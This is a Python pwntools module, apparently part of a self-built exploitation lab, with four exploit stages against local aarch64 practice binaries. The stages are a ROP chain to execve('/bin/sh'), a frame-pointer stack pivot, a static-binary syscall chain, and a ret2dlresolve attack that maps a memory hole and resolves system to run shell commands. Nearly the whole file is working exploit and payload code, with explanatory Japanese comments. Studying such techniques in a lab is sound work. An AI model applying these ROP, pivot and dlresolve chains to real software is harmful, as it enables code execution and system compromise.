"""ROP チェーン系の段階（11 / 16 / 20 / 21）"""
from .common import *  # noqa: F401,F403 —— 定数・起動・checksec・リークはここから

def run_level11() -> bool:
    """ROP チェーンで execve("/bin/sh", argv, NULL) を組み立てる。

    aarch64 の ret は x30 を見るので、各ガジェットは「設定するレジスタ」と
    「次に飛ぶ先（x30）」の 2 ワードをスタックから取る。x86 の pop rdi ; ret を
    並べる感覚だと、x30 を更新し忘れて1個目で止まる。

      gadget_set_x0  (ldp x0, x30, [sp], #16 ; ret)
      gadget_set_x1  (ldp x1, x30, [sp], #16 ; ret)
      gadget_set_x2  (ldp x2, x30, [sp], #16 ; ret)
      gadget_set_x8  (ldp x8, x30, [sp], #16 ; ret)
      gadget_syscall (svc #0 ; ret)
    """
    elf = ELF("./hello_aarch64", checksec=False)
    gx0, gx1, gx2, gx8, gsvc = (elf.symbols[n] for n in
                                ("gadget_set_x0", "gadget_set_x1", "gadget_set_x2",
                                 "gadget_set_x8", "gadget_syscall"))

    chain = (b"A" * OFFSET
             + p64(gx0) + p64(elf.symbols["binsh"])      # x0 = "/bin/sh"
             + p64(gx1) + p64(elf.symbols["argv_rop"])   # x1 = argv
             + p64(gx2) + p64(0)                         # x2 = NULL
             + p64(gx8) + p64(221)                       # x8 = __NR_execve
             + p64(gsvc))                                # svc #0
    if not clean(chain):
        log.failure("チェーンに空白バイトが混ざっている（scanf で切れる）")
        return False
    log.info(f"chain = {len(chain)} バイト / ガジェット {gx0:#x} {gx1:#x} {gx2:#x} {gx8:#x} {gsvc:#x}")

    io = process("./hello_aarch64")
    io.sendline(chain)
    io.shutdown("send")
    out = io.recvall(timeout=5).decode(errors="replace")
    print(out[-200:])
    return "PWNED_ROP_AARCH64" in out


def run_level16() -> bool:
    """フレームポインタ経由のスタックピボット。

    vuln() は 72 バイトしか読まないので、保存 x30 には届かない（戻り先は書けない）。
    代わりに middle() の保存 x29 を壊す。middle の epilogue は普通の ldp なので、
    偽の x29 がレジスタに載ったまま outer() に戻り、outer の `mov sp, x29` で sp が
    2段目のチェーン（.bss の stage）に移る。x86 の leave; ret に近いが、
    aarch64 は ldp で x29/x30 を同時に復元するぶん、壊す場所が1つ手前になる。
    """
    elf = ELF("./hello_aarch64_pivot", checksec=False)
    stage = elf.symbols["stage"]

    chain = bytearray(512)
    chain[8:16] = p64(elf.symbols["gadget_set_x0"])     # outer の ldp が読む x30
    chain[16:24] = p64(elf.symbols["binsh"])            # outer が x29+16 を puts する
    chain[32:40] = p64(elf.symbols["binsh"])            # x0（sp は +32 から始まる）
    chain[40:48] = p64(elf.symbols["gadget_set_x1"])
    chain[48:56] = p64(elf.symbols["argv_rop"])
    chain[56:64] = p64(elf.symbols["gadget_set_x2"])
    chain[64:72] = p64(0)
    chain[72:80] = p64(elf.symbols["gadget_set_x8"])
    chain[80:88] = p64(221)
    chain[88:96] = p64(elf.symbols["gadget_syscall"])

    io = process("./hello_aarch64_pivot")
    io.send(bytes(chain))                     # 1) .bss に2段目を置く
    io.send(b"A" * 64 + p64(stage))           # 2) middle の保存 x29 を stage に
    io.shutdown("send")
    out = io.recvall(timeout=5).decode(errors="replace")
    print(out[-200:])
    return "PWNED_ROP_AARCH64" in out


def run_level20() -> bool:
    """静的リンク版: libc が無いので syscall を直接組む。

    動的リンクの段階は「libc を漏らして system を呼ぶ」方向に伸びたが、静的リンクでは
    libc.so が無いので ret2libc も GOT 書き換えも %s のリークも使えない。代わりに
    libc.a のコードがバイナリ内にあるので、svc #0（syscall）のガジェットは 130 個ある。
    ここでは __getpid の中にある svc #0 ; ret を借りて execve を直に叩く。

    No PIE なのでリークも要らない。canary は -fno-stack-protector で切ってある。
    """
    elf = ELF("./hello_aarch64_static", checksec=False)
    g = lambda n: elf.symbols[n]
    # svc #0 ; ret をバイナリ内から探す（静的真なら libc.a のコードがそのまま入る）。
    # 自前の gadget_syscall も当たるので、libc.a 側（__getpid の近く）を選ぶ。
    hits = list(elf.search(asm("svc #0; ret")))
    anchor = elf.symbols.get("__getpid", 0)
    svc = min(hits, key=lambda a: abs(a - anchor)) if hits else None
    if svc is None:
        return False

    chain = (p64(g("gadget_set_x0")) + p64(g("binsh"))
             + p64(g("gadget_set_x1")) + p64(g("argv_static"))
             + p64(g("gadget_set_x2")) + p64(0)
             + p64(g("gadget_set_x8")) + p64(221)       # __NR_execve
             + p64(svc))
    payload = b"A" * 264 + b"B" * 8 + chain          # buf+264 が保存 x29、+272 が x30

    io = process("./hello_aarch64_static")
    io.send(payload)
    io.shutdown("send")
    out = io.recvall(timeout=6).decode(errors="replace")
    log.success(f"execve via libc.a の svc={svc:#x}（PIE 無し・libc.so 無し）")
    print(out[-200:])
    return "PWNED_STATIC_AARCH64" in out


def run_level21() -> bool:
    """ret2dlresolve。libc のアドレスを漏らさずに動的リンカへ system を解決させる。

    aarch64 の _dl_runtime_resolve は relocation の指定をスタックではなく x16 から作る。
    PLT0 は x16 を積んでから解決ルーチンを呼び、ルーチンは
        reloc_arg = 3 * (&GOT[n] - &GOT[2]) - 24
    を計算する。&GOT[n] は計算にしか使われないので、x16 に任意の 64 ビット値を渡せば
    reloc_arg を好きな値（＝.rela.plt からのバイトオフセット）にできる。

    さらに _dl_fixup は DT_VERSYM を sym_index で引く。偽シンボルは .bss に置くので
    index が大きく、その読み先（0x402ee4）はバイナリのセグメントの隙間で未マップ。
    そこで先に mmap(MAP_FIXED) でその穴を埋めてから解決させる。
    """
    elf = ELF("./hello_aarch64_dl", checksec=False)
    S = elf.symbols
    stage = S["stage"]
    rela_plt = elf.get_section_by_name(".rela.plt").header.sh_addr
    dynsym = elf.get_section_by_name(".dynsym").header.sh_addr
    dynstr = elf.get_section_by_name(".dynstr").header.sh_addr
    got2 = elf.get_section_by_name(".got.plt").header.sh_addr + 16
    plt0 = elf.get_section_by_name(".plt").header.sh_addr

    cmd = b"id; uname -m; echo PWNED_DLRESOLVE_AARCH64"
    layout = None
    for sym_off in range(8, 400, 24):
        for rela_off in range(0, 400, 8):
            if rela_off + 24 > sym_off:
                continue
            name_off = sym_off + 24
            cmd_off = name_off + 7
            if cmd_off + len(cmd) + 1 > 1000:
                continue
            if (stage + sym_off - dynsym) % 24:      # 偽シンボルは .dynsym の倍数位置
                continue
            byte_off = (stage + rela_off) - rela_plt
            if (byte_off + 24) % 3:                  # reloc_arg が 3 で割り切れる必要
                continue
            layout = dict(rela_off=rela_off, sym_off=sym_off, name_off=name_off,
                          cmd_off=cmd_off, sym_index=(stage + sym_off - dynsym) // 24,
                          F=got2 + (byte_off + 24) // 3)
            break
        if layout:
            break
    if not layout:
        return False

    payload = bytearray(1024)
    o = layout["rela_off"]
    payload[o:o + 8] = p64(stage + 0x300)                       # 解決結果の書き込み先
    payload[o + 8:o + 16] = p64((layout["sym_index"] << 32) | 1026)   # R_AARCH64_JUMP_SLOT
    s = layout["sym_off"]
    payload[s:s + 4] = p32(stage + layout["name_off"] - dynstr)  # st_name は .dynstr 相対
    payload[s + 4] = 0x12                                        # STB_GLOBAL | STT_FUNC
    payload[layout["name_off"]:layout["name_off"] + 7] = b"system\x00"
    payload[layout["cmd_off"]:layout["cmd_off"] + len(cmd) + 1] = cmd + b"\x00"
    cmd_addr = stage + layout["cmd_off"]

    chain  = p64(S["gadget_set_x0"]) + p64(0x402000)             # 未マップの穴を埋める
    chain += p64(S["gadget_set_x1"]) + p64(0x2000)
    chain += p64(S["gadget_set_x2"]) + p64(3)                    # PROT_READ|WRITE
    chain += p64(S["gadget_set_x3"]) + p64(0x32)                 # PRIVATE|ANON|FIXED
    chain += p64(S["gadget_set_x4"]) + p64(0xFFFFFFFFFFFFFFFF)
    chain += p64(S["gadget_set_x5"]) + p64(0)
    chain += p64(S["gadget_set_x8"]) + p64(222)                  # __NR_mmap
    chain += p64(S["gadget_svc_next"])
    chain += p64(S["gadget_set_x0"]) + p64(0)
    chain += p64(cmd_addr) + p64(S["gadget_set_x16"])
    chain += p64(layout["F"]) + p64(plt0)

    io = process("./hello_aarch64_dl")
    io.send(bytes(payload))
    io.send(b"A" * 264 + chain)
    io.shutdown("send")
    out = io.recvall(timeout=6).decode(errors="replace")
    log.success(f"sym_index={layout['sym_index']} F={layout['F']:#x} plt0={plt0:#x}（libc のリーク無し）")
    print(out[-200:])
    return "PWNED_DLRESOLVE_AARCH64" in out
